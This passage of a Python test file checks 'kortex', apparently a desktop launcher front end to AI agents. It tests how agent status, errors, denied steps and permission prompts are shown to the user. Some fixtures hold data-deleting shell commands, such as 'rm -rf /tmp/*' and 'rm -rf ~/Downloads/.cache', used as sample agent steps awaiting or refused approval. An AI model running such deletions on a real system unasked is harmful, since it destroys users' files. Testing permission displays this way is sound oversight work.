        nothing = dict(asked, permission="tracker_list_teams", always=[], tool={"messageID": "msg_1", "callID": "call_8"})
        self.assertEqual(asks(dict(state, permissions=[nothing])), "Allow tracker: list teams")
        outside = dict(PERMISSION, permission="external_directory", patterns=["/etc/*"], always=["/etc/*"])
        row = kortex.view(dict(state, permissions=[outside]))[0]
        self.assertEqual(row[1], "<b>Reaches outside your home folder</b><br>Allow access outside your home folder: /etc/*")
        self.assertNotIn("always", kinds(kortex.view(dict(state, permissions=[outside]))))  # it would hold for any step in it
        # a command that reaches outside: where, and the command, under the agent's words
        clean = "rm -rf ~/.cache/thumbnails && rm -rf /tmp/*"
        outside = dict(outside, patterns=["/tmp/*"], always=["/tmp/*"], metadata={"command": clean})
        state["messages"][1]["parts"].insert(0, text("I'll clear the thumbnail cache."))
        self.assertEqual(asks(dict(state, permissions=[outside])),
                         "Allow: I'll clear the thumbnail cache.<br>Access outside your home folder (/tmp/*): "
                         + kortex.markup(clean))

    def test_the_agent_asks_the_user(self):
        # opencode's `question` tool: kortex showed "Working" until the user gave up.
        q = {"id": "que_1", "index": 0, "of": 1, "question": "Which team?", "options": ["Design", "Platform"]}
        state = dict(busy(tool("question", "running")), questions=[q])
        rows = kortex.view(state, 5, "opencode")
        self.assertEqual([(m[0].split(SEP)[0], m[1]) for m in rows[:4]], [
            ("question", "kortex asks: Which team?"), ("option", "Design"), ("option", "Platform"),
            ("answer", "Waiting for your answer")])
        self.assertIn("Type your answer", kortex.view(dict(state, questions=[dict(q, options=[])]))[0][1])
        icons = {a[0]: a[2] for a in kortex.ACTIONS}
        self.assertNotEqual(icons["allow-once"], icons["allow-always"])

    def test_patterns_without_a_command(self):
        state = {"messages": [], "status": ("idle", ""), "permissions": [FETCH]}
        rows = kortex.view(state)
        self.assertEqual(rows[0][1], "<b>Sends this address to the web</b><br>Allow reading a web page: https://example.org/")
        # one Always let every later address, with anything in it, go to any host
        self.assertEqual(kinds(rows), ["permission", "allow", "deny"])
        listed = dict(FETCH, permission="list", patterns=["/home/u"], metadata={})
        self.assertEqual(kortex.view(dict(state, permissions=[listed]))[2][1].split("<br>")[0],
                         "Always allow: looking at a folder, whatever it is given")

    def test_single_line_text_stays_plain(self):
        self.assertEqual(kortex.match("ask" + SEP + "a <b>", "a <b>")[1], "a <b>")

    def test_working_before_a_word(self):
        state = {"messages": [user("hi")], "status": ("busy", ""), "permissions": []}
        rows = kortex.view(state, 3)
        m = rows[0]
        self.assertEqual((m[0], m[1], m[4]["multiline"]), ("answer", "Working · 3 s", False))
        self.assertEqual(m[4]["actions"], ["terminal"])  # nothing to copy yet
        # its words, its steps in a word each, the way to the panel: one line each, so
        # the window keeps its height while the agent works
        self.assertEqual([(r[0], r[1]) for r in rows[1:]], [
            ("info" + SEP + "said", "Nothing said yet"), ("info" + SEP + "done", "No steps yet"),
            ("steps", "Show every step")])
        self.assertFalse(any(r[4]["multiline"] for r in rows))
        self.assertEqual(len({r[0] for r in rows}), len(rows))  # KRunner tells rows apart by their id

    def test_the_status_says_what_the_agent_wrote_or_thought_last(self):
        state = busy(reasoning("The user  greets me;\nI <should> greet back."))
        m = kortex.view(state, 12)[0]
        self.assertEqual(m[1], "Thinking · 12 s · I <should> greet back.")  # one line, plain text
        state["messages"][1]["parts"].append(text("Hello there, nice to see you!"))  # then it answers
        rows = kortex.view(state, 75)
        self.assertEqual(rows[0][1], "Working · 1 min 15 s")
        self.assertEqual(rows[1][1], "Hello there, nice to see you!")  # its words have a row of their own, whole
        state["messages"][1]["parts"].append(reasoning("x" * 500))
        state["status"] = ("idle", "")  # done: its thoughts are not part of the answer
        [m] = kortex.view(state)
        self.assertEqual((m[1], m[4]["multiline"]), ("Hello there, nice to see you!", True))

    def test_retrying(self):
        state = dict(busy(text("x")), status=("retry", "rate limited"))
        # the seconds go on; whose limit it is: during a request to a service, a limit read as its
        self.assertEqual(kortex.view(state, 5)[0][1], "Retrying · 5 s · rate limit at the provider")
        self.assertEqual(kortex.view(state, 5)[1][1], "Your AI provider: rate limited")  # its words under it
        reply = assistant(text("x"))
        reply["info"]["providerID"] = "custom"
        state["messages"][1] = reply
        with tempfile.TemporaryDirectory() as home, mock.patch.dict(os.environ, {"OPENCODE_CONFIG": home + "/oc.json"}):
            Path(home, "oc.json").write_text('{"provider": {"custom": {"name": "Your own · api.example.eu"}}}')
            rows = kortex.view(state, 5)
            self.assertEqual(rows[0][1], "Retrying · 5 s · rate limit at api.example.eu")
            self.assertEqual(rows[1][1], "Your AI provider (api.example.eu): rate limited")

    def test_a_provider_that_cannot_be_reached_is_named(self):
        # A minute of "working", then a raw transport error with no hint what to do; it
        # named the provider by its id and a command that fails (`patina ai on patina`).
        error = {"name": "APIError", "data": {"message": "Cannot connect to API: connect ECONNREFUSED 127.0.0.1:9"}}
        reply = assistant(error=error)
        reply["info"]["providerID"] = "custom"
        state = {"messages": [user("x"), reply], "status": ("idle", ""), "permissions": []}
        with tempfile.TemporaryDirectory() as home, mock.patch.dict(os.environ, {"OPENCODE_CONFIG": home + "/oc.json"}):
            [row] = kortex.view(state)
            self.assertEqual(row[1].split("<br>"), [
                ("The agent could not reach its provider (custom). Check its address and key with patina ai login."), "Cannot connect to API: connect ECONNREFUSED 127.0.0.1:9"])
            Path(home, "oc.json").write_text('{"provider": {"custom": {"name": "Your own · api.example.eu"}}}')
            self.assertIn("its provider (api.example.eu).", kortex.view(state)[0][1])
        self.assertEqual(kortex.why_stopped([], "Proxy refused to open a tunnel: 502 Bad Gateway").split("\n")[0],
                         "The agent could not reach its provider. Check its address and key with patina ai login.")
        self.assertEqual(kortex.why_stopped([], "The model ran out of context"), "The model ran out of context")
        self.assertEqual(kortex.retry_message({"type": "retry", "attempt": 3, "message": "ECONNREFUSED"}),
                         "ECONNREFUSED · try 3")
        # while it retries: what that means at once, not the provider's line of 125 characters,
        # and the same rows as while it works, so the palette holds still
        said = "Cannot connect to API: ECONNREFUSED: Unable to connect. Is the computer able to access the url?"
        retrying = dict(busy(), status=("retry", said + " · try 2"))
        rows = kortex.view(retrying, 7)
        self.assertEqual(rows[0][1], "Retrying · 7 s · can't reach the provider · try 2")
        self.assertEqual(rows[1][1], "Can't reach your AI provider · try 2 · patina ai login checks it")
        self.assertEqual(kinds(rows), ["answer", "info", "info", "steps"])
        self.assertEqual(kinds(kortex.view(busy(), 9)), kinds(rows))  # between two tries
        # a closed palette is told after a while of retries, not only of a limit that lasts
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        oc.history, oc.state = [user("x")], ("retry", "ECONNREFUSED · try 2")
        k.tick()
        clock.t += kortex.TELL_RETRY
        k.tick()
        self.assertEqual(desk.notes[-1][0], "kortex waits for the provider")
        self.assertEqual(desk.notes[-1][1], "Can't reach your AI provider · try 2 · patina ai login checks it<br>x<br>"
                                            "It tries again by itself. Show opens the conversation, where Stop ends it.")
        k.tick()
        self.assertEqual(sum(n[0] == "kortex waits for the provider" for n in desk.notes), 1)
        oc.history, oc.state = state["messages"], ("idle", "")
        k.tick()
        self.assertEqual(desk.notes[-1][0], "kortex stopped")
        self.assertIn("could not reach its provider (custom)", desk.notes[-1][1])

    def test_a_provider_s_error_is_said_in_words(self):
        # A model the provider lacks showed as a Python dict.
        said = "{'error': {'message': 'Model not found: Qwen 9.9 99B', 'type': 'invalid_request_error'}}"
        self.assertEqual(kortex.why_stopped([], said).split("\n"), [
            "Model not found: Qwen 9.9 99B", "Pick another model with patina ai login."])
        self.assertEqual(kortex.why_stopped([], '{"error": {"message": "Quota used up", "code": 7}}'), "Quota used up")
        # One the agent's settings do not list: opencode stores the request and goes idle,
        # without a reply or an error; the palette showed nothing for 200 s.
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        oc.history, oc.state = [user("x")], ("idle", "")
        k.tick()
        self.assertEqual(desk.notes, [])  # a moment before it begins is no silence
        clock.t += kortex.NOT_TAKEN_AFTER
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex stopped", kortex.markup(kortex.NOT_TAKEN)))
        self.assertIn(kortex.NOT_TAKEN, [m[1] for m in k.match("kortex ›")])

    def test_the_palette_has_a_row_before_the_agent_says_it_works(self):
        # opencode has the request and is still idle for a moment: the palette had no
        # rows then, which the README's demo showed as an empty window.
        k, oc, _desk, _clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        oc.history, oc.state = [user("x")], ("idle", "")
        k.tick()
        self.assertEqual([m[1].split(" · ")[0] for m in k.match("kortex ›")], ["Working"])

    def test_a_step_of_a_service_says_what_it_was_given(self):
        step = tool("tracker_update_issue", id="DES-103", priority="high", labels=["x"])
        self.assertEqual(kortex.tool_line(step), "tracker_update_issue id=DES-103, priority=high")
        self.assertEqual(kortex.tool_line(tool("cloud_list_notes")), "cloud_list_notes")
        long = kortex.tool_line(tool("cloud_create_note", title="t", content="x" * 300))
        self.assertTrue(len(long) < 125 and long.endswith("…"), long)

    def test_a_denied_step_does_not_end_in_done(self):
        # opencode ends the turn when a step is denied; the palette said "Done.", or
        # what the agent had said before, as if it had gone on.
        no = tool("bash", "error", command="rm -rf ~/Downloads/.cache")
        no["state"]["error"] = "The user rejected permission to use this specific tool call."
        state = {"messages": [user("clean up"), assistant(no)], "status": ("idle", ""), "permissions": []}
        answer, steps = kortex.view(state)
        self.assertEqual(steps[0], "steps")
        self.assertEqual(answer[1], kortex.DENIED)
        self.assertEqual(answer[4]["subtext"], "Enter copies · 1 step")
        self.assertEqual(kortex.tool_line(no), "bash rm -rf ~/Downloads/.cache (denied)")
        state["messages"] = [user("clean up"), assistant(text("I will delete the cache."), no)]
        # that it stopped and nothing changed first; the agent's words after, as its plan
        self.assertEqual(kortex.view(state)[0][1], kortex.DENIED + "<br>What it had planned: I will delete the cache.")
        state["messages"] = [user("clean up"), assistant(no, text("Then I leave it."))]  # an agent that goes on
        self.assertEqual(kortex.view(state)[0][1], "Then I leave it.")
        state["messages"] = [user("clean up"), assistant(tool("bash", command="true"))]
        self.assertEqual(kortex.view(state)[0][1], kortex.UNFINISHED)
        # what ran before the step denied: "I'll clean the caches" read as if nothing had
        ran = [tool("bash", command="rm -rf ~/.cache/pip/*"), tool("bash", command="du -sh ~/.cache")]
        state["messages"] = [user("clean up"), assistant(text("I'll clean the caches."), *ran, no)]
        self.assertEqual(kortex.answer_of(state["messages"]), [
            kortex.DENIED_AFTER, "What ran before it: rm -rf ~/.cache/pip/* · du -sh ~/.cache",
            "What it had planned: I'll clean the caches."])
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "clean up", "", menu=True)
        oc.history = [user("clean up"), assistant(text("I will delete the cache."), no)]
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex answered", kortex.DENIED
                                              + "<br>What it had planned: I will delete the cache."))

    def test_a_retry_says_why_and_when(self):
        # opencode's status of a request its provider put off: the provider's words may be
        # an offer, opencode's title says what happened, and `next` when it tries again.
        limit = {"type": "retry", "attempt": 1, "message": "Free usage exceeded, subscribe to Go",
                 "action": {"reason": "free_tier_limit", "title": "Free limit reached"}, "next": 4_000_000}
        at = time.strftime("%H:%M", time.localtime(4000))
        self.assertEqual(kortex.retry_message(limit, now=lambda: 1000), f"Free limit reached · next try {at}")
        self.assertEqual(kortex.retry_message(limit, now=lambda: 3990), "Free limit reached")  # in a moment
        self.assertEqual(kortex.retry_message({"type": "retry", "message": "rate limited"}), "rate limited")
        self.assertEqual(kortex.retry_message({"type": "busy"}), "")
        self.assertEqual(kortex.retry_message({"type": "retry", "message": "x", "next": "soon"}), "x")

    def test_no_step_rows_while_the_agent_works(self):
        # a chat: the commands are the panel's (Show what the agent does)
        state = busy(text("Looking."), tool("bash", command="apt-cache search claude"), tool("read", filePath="/etc/x"))
        matches = kortex.view(state, 9)
        self.assertEqual([m[0] for m in matches], ["answer", "info" + SEP + "said", "info" + SEP + "done", "steps"])
        self.assertEqual(matches[0][1], "Working · 9 s · reading a file")  # a step was the last thing it did
        self.assertEqual(matches[1][1], "Looking.")
        self.assertEqual(matches[2][1], "Done so far: apt-cache · read a file")  # a word each, not the commands
        self.assertIn("terminal", matches[0][4]["actions"])
        self.assertFalse(any(m[4]["multiline"] for m in matches))  # one line each: the window holds still

    def test_done_the_answer_and_its_steps_on_one_row(self):
        state = busy(text("Looking."), tool("bash", command="df -h"), tool("bash", command="du -sh ~"),
                     text("Your disk is full of <caches>."))
        state["status"] = ("idle", "")
        matches = kortex.view(state)
        self.assertEqual([m[0] for m in matches], ["answer", "steps"])
        # what it said after its last step: "Looking." is how it got there
        self.assertEqual(matches[0][1], "Your disk is full of &lt;caches&gt;.")
        self.assertEqual(matches[0][4]["subtext"], "Enter copies · 2 steps")

    def test_an_agent_that_stops_after_a_step_did_not_say_it_is_done(self):
        # "schedule a weekly cleanup": the palette showed the plan with the cron job, and
        # there was none.
        plan = "I'll create a cleanup script and add a weekly cron job."
        state = {"messages": [user("x"), assistant(text(plan), tool("write", filePath="/home/u/c.sh"))],
                 "status": ("idle", ""), "permissions": []}
        self.assertEqual(kortex.view(state)[0][1], plan + "<br>" + kortex.UNFINISHED)
        state["messages"] = [user("x"), assistant(text("Looking."), tool("bash", command="ls"),
                                                  text("I'll clean what's safe to clean now:"))]
        self.assertEqual(kortex.answer_of(state["messages"]), ["I'll clean what's safe to clean now:", kortex.UNFINISHED])
        state["messages"] = [user("x"), assistant(text("Looking."), tool("bash", command="ls"), text("All clean."))]
        self.assertEqual(kortex.answer_of(state["messages"]), ["All clean."])
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        oc.history = [user("x"), assistant(text(plan), tool("write", filePath="/home/u/c.sh"))]
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex answered", kortex.markup(plan + "\n" + kortex.UNFINISHED)))

    def test_done_with_steps_alone(self):
        # "Done." after `mkdir -p ~/.config/systemd/user`, with nothing in it, and after a
        # read whose list was only in the agent's thoughts
        state = busy(tool("bash", command="patina theme mode light"))
        state["status"] = ("idle", "")
        self.assertEqual([m[1] for m in kortex.view(state)], [kortex.UNFINISHED, "Show every step"])
        state["messages"][1]["parts"].insert(0, reasoning("Open: PLA-101, PLA-102."))
        self.assertEqual(kortex.answer_of(state["messages"]), ["Its last thought: Open: PLA-101, PLA-102.",
                                                               kortex.UNFINISHED])

    def test_words_that_announce_more_are_not_an_answer(self):
        for said in ("Let me create the timer.", "I'll now enable it.", "Now I will write the unit file.",
                     "Okay, let me check the logs:"):
            state = busy(tool("bash", command="ls"), text(said))
            self.assertEqual(kortex.answer_of(state["messages"]), [said, kortex.UNFINISHED], said)
        for said in ("The timer runs every Monday.", "Let me know if you want it daily.", "I'll be here if you need more."):
            state = busy(tool("bash", command="ls"), text(said))
            self.assertEqual(kortex.answer_of(state["messages"]), [said], said)

    def test_a_reply_without_a_word_says_so(self):
        # The model thought and ended its turn: the palette showed nothing for minutes,
        # and the notification "kortex answered: Done.".
        state = {"messages": [user("how much zram?"), assistant(reasoning("The user is asking"))],
                 "status": ("idle", ""), "permissions": []}
        [row] = kortex.view(state, None, "opencode")
        self.assertEqual((row[0], row[1]), ("continue" + SEP + "how much zram?",
                                            kortex.NO_ANSWER + "<br>Its last thought: The user is asking"))
        self.assertEqual(row[4]["subtext"], "opencode · Enter asks again")
        self.assertEqual(kortex.view(dict(state, messages=[user("x")]), 0), [])  # sent a moment ago, not begun yet
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "how much zram?", "", menu=True)
        oc.history = state["messages"]
        k.tick()
        self.assertEqual(desk.notes[-1][0], "kortex stopped")
        self.assertTrue(desk.notes[-1][1].startswith(kortex.NO_ANSWER))
        k.run(row[0], "")  # Enter asks the same again, in the conversation
        self.assertEqual(oc.asked[-1], ("ses_1", "how much zram?"))

    def test_an_answer_cut_off_by_its_server_says_so(self):
        # opencode killed mid-essay: after its restart the text read as the whole answer.
        essay = assistant(text("Franconia's history begins … The Treaty of Verdun in 8"))
        essay["info"]["time"] = {"created": 1}
        state = {"messages": [user("an essay"), essay], "status": ("idle", ""), "permissions": []}
        self.assertEqual(kortex.view(state)[0][1].split("<br>"),
                         [kortex.CUT_OFF, "Franconia's history begins … The Treaty of Verdun in 8"])
        self.assertEqual(kortex.ending(state["messages"]), ("kortex stopped", kortex.CUT_OFF))
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "an essay", "", menu=True)
        oc.history = state["messages"]
        k.tick()
        self.assertEqual(desk.notes, [])  # it may be stamped complete a moment later
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex stopped", kortex.CUT_OFF))
        essay["parts"] = []  # nothing written yet
        self.assertEqual(kortex.view(state)[0][1], kortex.CUT_OFF)
        essay["info"]["time"]["completed"] = 2  # done: a reply without a word
        self.assertEqual(kortex.view(state)[0][1], kortex.NO_ANSWER)
        essay["parts"] = [text("The whole essay.")]
        self.assertEqual(kortex.view(state)[0][1], "The whole essay.")

    def test_the_agent_stopped(self):
        state = busy(tool("bash", command="ls"), error={"name": "APIError", "data": {"message": "overloaded"}})
        state["status"] = ("idle", "")
        matches = kortex.view(state)
        self.assertEqual([(m[0], m[1]) for m in matches], [("answer", "overloaded")])

    def test_long_answer_keeps_the_start(self):
        # It kept the end: a list of seven tickets began at the sixth.
        state = {"messages": [user("hi"), assistant(text("START " + "word " * 1000 + "END"))], "status": ("idle", ""),
                 "permissions": []}
        shown = kortex.view(state)[0][1]
        self.assertTrue(shown.startswith("START word"))
        self.assertTrue(shown.endswith("word<br>" + kortex.MORE))
        self.assertLessEqual(len(shown), kortex.MAX_ANSWER + len(kortex.MORE) + 4)

    def test_a_long_answer_fits_a_small_screen(self):
        # 1,500 characters of an essay with headings and a list were a row taller than a
        # 768-px screen, and "Show what the agent does has the rest" named an icon.
        essay = "\n".join(f"- point {i}" for i in range(40))
        state = {"messages": [user("an essay"), assistant(text(essay))], "status": ("idle", ""), "permissions": []}
        answer, more = kortex.view(state, None, "opencode")
        lines = answer[1].split("<br>")
        self.assertEqual((len(lines), lines[-1]), (kortex.MAX_LINES + 1, kortex.MORE))
        self.assertEqual((more[0], more[1]), ("more", "Show the whole answer"))
        wrapped = "\n".join(["x " * 200] * 3)  # long lines count as the lines they wrap to
        self.assertLessEqual(len(kortex.shorten(wrapped)), kortex.MAX_LINES * kortex.LINE + len(kortex.MORE) + 1)
        self.assertEqual(kortex.shorten("short\nanswer"), "short\nanswer")
        self.assertEqual(len(kortex.view(dict(state, messages=[user("x"), assistant(text("Short."))]))), 1)
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "an essay", "")
        oc.history = state["messages"]
        with mock.patch.object(kortex, "find_opencode", return_value="/usr/bin/opencode"):
            k.run("more", "")  # Enter on it opens the panel
        self.assertEqual(desk.launched[0][0][-2:], ["--session", "ses_1"])

    def test_an_answer_s_markdown_is_read(self):
        said = ("Your home is 1.6 GB:\n\n| Path | Size |\n|---|---|\n| `~/.npm` | 506 MB |\n\n### Next\n"
                "- **npm cache**: run `npm cache clean`\n```\nnpm cache clean --force\n```\na < b * c")
        self.assertEqual(kortex.rich(said, ""), "Your home is 1.6\u00a0GB:<br><br>Path · Size<br>~/.npm · 506\u00a0MB<br><br><b>Next</b>"
                         "<br>• <b>npm cache</b>: run npm cache clean<br>npm cache clean --force<br>a &lt; b * c")

    def test_stopped_by_the_user(self):
        state = busy(tool("bash", command="sleep 60"), error={"name": "MessageAbortedError", "data": {"message": "Aborted"}})
        state["status"] = ("idle", "")
        [row, _steps] = kortex.view(state)
        self.assertEqual((row[1], row[2]), (kortex.STOPPED, kortex.ICON))  # the user's own Stop: no error
        # what it wrote until then stays
        state["messages"][1]["parts"].append(text("Franconia's history begins with"))
        self.assertEqual(kortex.view(state)[0][1], "Franconia's history begins with<br>" + kortex.STOPPED)
        self.assertEqual(kortex.ending(state["messages"]), ("kortex stopped", "Franconia's history begins with\n"
                                                            + kortex.STOPPED))
        working = busy(text("x"))
        self.assertEqual(kortex.view(working, 3, "opencode", True)[0][4]["actions"], ["terminal", "stop"])
        self.assertEqual(kortex.view(working, 3, "Hermes")[0][4]["actions"], ["terminal"])


class Runner(unittest.TestCase):
    def test_ask_needs_no_server(self):
        k, oc, _desk, _ = new()
        oc.fail = "down"
        self.assertEqual([m[0] for m in k.match("ai hello")], ["ask" + SEP + "hello"])

    def test_any_search_is_offered_to_the_agent(self):
        k, oc, desk, _ = new()
        oc.fail = "down"  # offering it needs no server
        self.assertEqual(k.config(menu=True), {"MinLetterCount": 3})
        self.assertEqual(k.config(), {"MinLetterCount": 1})  # every search, from its first letter
        for menu in (True, False):
            [m] = k.match("wifi settings ", menu=menu)
            self.assertEqual(m[0], "ask" + SEP + "wifi settings")
            self.assertEqual(m[1], "Ask kortex: wifi settings")
            self.assertEqual(m[4]["subtext"], "Search, ask, fix")
            self.assertEqual((m[3], m[4]["category"]), (0.1, kortex.CATEGORY_LOWEST))  # below what Plasma finds
        self.assertEqual(k.match("ko"), [])
        self.assertEqual(k.match("ai hello", menu=True)[0][0], "ask" + SEP + "hello")
        oc.fail = None
        k.run(m[0], "")
        self.assertEqual(oc.asked, [("ses_1", "wifi settings")])
        self.assertEqual(desk.queries, ["kortex › "])

    def test_a_question_comes_first(self):
        k, *_ = new()
        [m] = k.match("why is my wifi slow")
        self.assertEqual((m[0], m[3], m[4]["category"]), ("ask" + SEP + "why is my wifi slow", 1.0,
                                                          kortex.CATEGORY_RELEVANCE))
        k.run(m[0], "")
        ids = [m[0] for m in k.match("and how do I fix it?", menu=True)]
        self.assertEqual(ids, ["ask" + SEP + "and how do I fix it?", "continue" + SEP + "and how do I fix it?"])

    def test_another_search_leaves_the_conversation(self):
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "x", "")
        k.match("kortex ›")
        self.assertTrue(k.viewing)
        k.match("firefox")  # the user types another search over it
        self.assertFalse(k.viewing)
        oc.history = [user("x"), assistant(text("news"))]
        k.tick()
        self.assertEqual(desk.queries, ["kortex › "])  # the search stays

    def test_the_rows_say_kortex_and_the_hint_names_the_agent(self):
        k = kortex.Kortex(kortex.Hermes("http://127.0.0.1:1", "key"), FakeDesktop())
        self.assertEqual(k.match("fix my wifi", menu=True)[0][1], "Ask kortex: fix my wifi")
        self.assertEqual(k.ask_matches("hello")[0][4]["subtext"], "Ask kortex · Enter")
        self.assertEqual(k.ask_matches("")[0][1], "Ask kortex: type your request")
        self.assertEqual(k.ask_matches("")[0][4]["subtext"], "Hermes answers")
        self.assertEqual(k.marker, "kortex ›")

    def test_the_start_menu_opens_the_conversation_in_the_palette(self):
        k, oc, desk, _ = new()
        self.assertEqual([m[0] for m in k.match("ai ›", menu=True)], ["hint"])
        k.run("ask" + SEP + "x", "")
        oc.pending = [PERMISSION]
        ids = [m[0] for m in k.match("ai › and y", menu=True)]
        self.assertEqual(ids, ["continue" + SEP + "and y", "show"])  # no permission it cannot answer
        self.assertFalse(k.viewing)
        k.run("show", "")
        self.assertEqual(desk.queries, ["kortex › ", "kortex › "])

    def test_ask_then_view(self):
        k, oc, desk, _ = new()
        k.run("ask" + SEP + "switch to the light theme", "")
        self.assertEqual(oc.created, ["switch to the light theme"])
        self.assertEqual(oc.asked, [("ses_1", "switch to the light theme")])
        self.assertEqual(desk.queries, ["kortex › "])
        oc.history = [user("switch to the light theme")]
        oc.state = ("busy", "")
        oc.pending = [PERMISSION]
        ids = [m[0] for m in k.match("ai ›")]
        self.assertEqual(ids, ["permission" + SEP + "per_1", "allow" + SEP + "per_1", "deny" + SEP + "per_1", "answer"])
        self.assertTrue(k.viewing)

    def test_continue_offered_with_a_conversation(self):
        k, oc, _desk, _ = new()
        k.run("ask" + SEP + "first", "")
        ids = [m[0] for m in k.match("ai second")]
        self.assertEqual(ids, ["ask" + SEP + "second", "continue" + SEP + "second"])
        k.run("continue" + SEP + "second", "")
        self.assertEqual(oc.asked[-1], ("ses_1", "second"))
        self.assertEqual(oc.created, ["first"])

    def test_permission_needs_an_action(self):
        k, oc, _desk, _ = new()
        k.run("ask" + SEP + "x", "")
        k.run("permission" + SEP + "per_1", "")  # Enter alone answers nothing
        self.assertEqual(oc.replies, [])
        k.run("permission" + SEP + "per_1", "allow-once")
        k.run("permission" + SEP + "per_2", "deny")
        k.run("permission" + SEP + "per_3", "allow-always")
        self.assertEqual(oc.replies, [("per_1", "once"), ("per_2", "reject"), ("per_3", "once")])  # never "always"

    def test_unreadable_permission_is_shown_but_not_answered(self):
        k, oc, desk, _ = new()
        k.run("ask" + SEP + "x", "")
        oc.pending = [dict(kortex.UNREADABLE, sessionID="ses_1")]
        stuck = [m for m in k.match("ai ›") if m[0] == "stuck"]
        self.assertEqual(len(stuck), 1)
        self.assertEqual(stuck[0][4]["actions"], [])
        k.run("stuck", "")
        self.assertEqual((desk.launched, oc.replies), ([], []))

    def test_permissions_400_come_from_the_event_stream(self):
        oc = kortex.Opencode("http://127.0.0.1:1", "secret")

        def fail(code):
            def request(*_args, **_kwargs):
                cause = kortex.urllib.error.HTTPError("http://127.0.0.1:1/permission", code, "x", {}, None)
                raise kortex.AgentError(f"GET /permission: {cause}") from cause
            return request

        with mock.patch.object(oc, "request", fail(400)):
            self.assertEqual(oc.permissions("ses_1"), [kortex.UNREADABLE])
            oc.asked = {"per_9": FETCH}
            self.assertEqual(oc.permissions("ses_1"), [FETCH])
            self.assertEqual(oc.permissions("ses_2"), [])  # the 400 is ses_1's request
        with mock.patch.object(oc, "request", fail(500)), self.assertRaises(kortex.AgentError):
            oc.permissions("ses_1")

    def test_what_a_sub_agent_asks_is_asked_here(self):
        # A conversation the agent starts for a part of the work (its `task` tool) asks
        # under its own id; kortex showed nothing, and both waited for good.
        oc = kortex.Opencode("http://127.0.0.1:1", "secret")
        child = dict(FETCH, id="per_2", sessionID="ses_child")
        asked = {"id": "que_1", "sessionID": "ses_child", "questions": [
            {"question": "Which team?", "header": "Team", "options": [{"label": "Design", "description": "d"}]}]}
        answers = {"/session/ses_1/children": [{"id": "ses_child"}], "/permission": [child, dict(FETCH, sessionID="ses_9")],
                   "/question": [asked]}
        with mock.patch.object(oc, "request", lambda _method, path, *_a, **_k: answers[path]):
            self.assertEqual(oc.permissions("ses_1"), [child])
            self.assertEqual(oc.questions("ses_1"), [
                {"id": "que_1", "index": 0, "of": 1, "question": "Which team?", "options": ["Design"], "about": ["d"]}])
            self.assertEqual(oc.family("ses_1"), {"ses_1", "ses_child"})

    def test_copy_and_terminal(self):
        k, oc, desk, _ = new()
        k.run("ask" + SEP + "x", "")
        oc.history = [user("x"), assistant(text("the answer"))]
        k.run("answer", "")
        self.assertEqual(desk.copied, ["the answer"])
        with mock.patch.object(kortex, "find_opencode", return_value="/usr/bin/opencode"):
            k.run("answer", "terminal")  # Show what the agent does
        command, env = desk.launched[0]
        self.assertEqual(command, ["konsole", "-e", "/usr/bin/opencode", "attach", oc.url, "--session", "ses_1"])
        self.assertEqual(env, {"OPENCODE_SERVER_PASSWORD": "secret"})
        self.assertNotIn("secret", command)
        self.assertEqual(desk.docked, [4242])  # the terminal's window goes to the right edge

    def test_the_hint_edits_the_agent_s_instructions(self):
        # With patina, its own command in a terminal, which keeps the user's instructions
        # beside patina's for either agent; without it, the agent's own file.
        k, _oc, desk, _ = new()
        self.assertEqual(k.hint()[4]["actions"], ["instructions"])
        self.assertIn("instructions", [a[0] for a in kortex.ACTIONS])
        k.run("hint", "instructions")
        self.assertEqual(desk.edited, [Path("/home/u/.config/opencode/AGENTS.md")])
        self.assertEqual(desk.launched, [])
        desk.has_patina = "/home/u/.local/share/patina/bin/patina"
        k.run("hint", "instructions")
        self.assertEqual(desk.launched, [(["konsole", "-e", desk.has_patina, "ai", "prompt"], {})])
        self.assertEqual(desk.docked, [])  # an editor, not the panel
        k.run("hint", "")  # Enter on the hint does nothing, as before
        self.assertEqual(len(desk.launched), 1)

    def test_the_agents_own_instructions_files(self):
        with mock.patch.dict(os.environ, {"XDG_CONFIG_HOME": "/c", "HERMES_HOME": "/h"}):
            self.assertEqual(kortex.Opencode("u").instructions_file(), Path("/c/opencode/AGENTS.md"))
            self.assertEqual(kortex.Hermes("u").instructions_file(), Path("/h/SOUL.md"))

    def test_patina_is_found_by_its_checkout(self):
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "bin").mkdir()
            (Path(d) / "bin/patina").write_text("")
            with mock.patch.dict(os.environ, {"PATINA_PATH": d}):
                self.assertEqual(kortex.find_patina(), str(Path(d) / "bin/patina"))
            with mock.patch.dict(os.environ, {"PATINA_PATH": "", "PATH": "", "HOME": d}):
                self.assertIsNone(kortex.find_patina())

    def test_the_panel_without_a_conversation(self):
        oc = kortex.Opencode("http://127.0.0.1:4096", "secret")
        with mock.patch.object(kortex, "find_opencode", return_value="/usr/bin/opencode"), \
                mock.patch.object(oc, "start"):
            self.assertEqual(oc.attach(None)[0], ["/usr/bin/opencode", "attach", "http://127.0.0.1:4096"])
        hermes = kortex.Hermes.from_environment()
        with mock.patch.object(kortex, "find_hermes", return_value="/usr/bin/hermes"):
            self.assertEqual(hermes.attach(None)[0], ["/usr/bin/hermes"])
            self.assertEqual(hermes.attach("s1")[0], ["/usr/bin/hermes", "--resume", "s1"])
        k, oc, desk, _ = new()
        with mock.patch.object(kortex, "find_opencode", return_value="/usr/bin/opencode"):
            k.panel()  # Meta+Shift+A before any request
        self.assertEqual(desk.launched[0][0], ["konsole", "-e", "/usr/bin/opencode", "attach", oc.url])
        self.assertEqual(desk.docked, [4242])

    def test_a_panel_that_does_not_open_says_so(self):
        # Meta+Shift+A failed without a word, and its error showed later in the
        # conversation as "Not sent", for good.
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        oc.history = [user("x"), assistant(text("Hello."))]
        k.tick()
